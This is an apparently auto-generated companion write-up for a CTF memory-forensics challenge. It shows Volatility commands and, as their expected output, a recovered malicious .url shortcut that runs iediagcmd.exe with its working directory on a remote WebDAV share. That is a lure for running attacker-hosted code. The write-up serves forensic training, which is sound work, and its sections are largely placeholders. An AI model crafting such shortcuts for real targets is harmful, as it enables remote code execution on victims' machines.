# Ophelia's Truth 1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-027596A6A01F70B6`
> Repository: Cryptonite-MIT/niteCTF-2025
> Original path: forensics/ophelias_truth_1/README.md
> Source: https://github.com/Cryptonite-MIT/niteCTF-2025/blob/4843a9002bdabb7897a5a3d6ec8e225999dabf55/forensics/ophelias_truth_1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `malware_analysis`
**Platform:** NiteCTF 2025
**Difficulty:** 

## Description

Public nitectf 2025 write-up for Ophelia's Truth 1.

## Concept

Public nitectf 2025 write-up for Ophelia's Truth 1.

## Objective

Reproduce the documented solution for Ophelia's Truth 1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

python, file, volatility

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
python vol.py -f ophelia.raw windows.filescan.FileScan | grep dna

0xc50d0c562a90.0\Users\Igor\Documents\Important Links\dna_analysis_portal.url
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
python vol.py -f ophelia.raw windows.dumpfiles.DumpFiles --virtaddr=0xc50d0c562a90
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** [InternetShortcut]
URL=C:\Program Files\Internet Explorer\iediagcmd.exe
WorkingDirectory=\\{target_ip}\webdav\\
ShowCommand=7
IconIndex=13
IconFile=C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe
Modified=20F06BA06D07BD014D

## Source

- Repository: `Cryptonite-MIT/niteCTF-2025`
- Path: `forensics/ophelias_truth_1/README.md`
- Commit: `4843a9002bdabb7897a5a3d6ec8e225999dabf55`
- URL: https://github.com/Cryptonite-MIT/niteCTF-2025/blob/4843a9002bdabb7897a5a3d6ec8e225999dabf55/forensics/ophelias_truth_1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
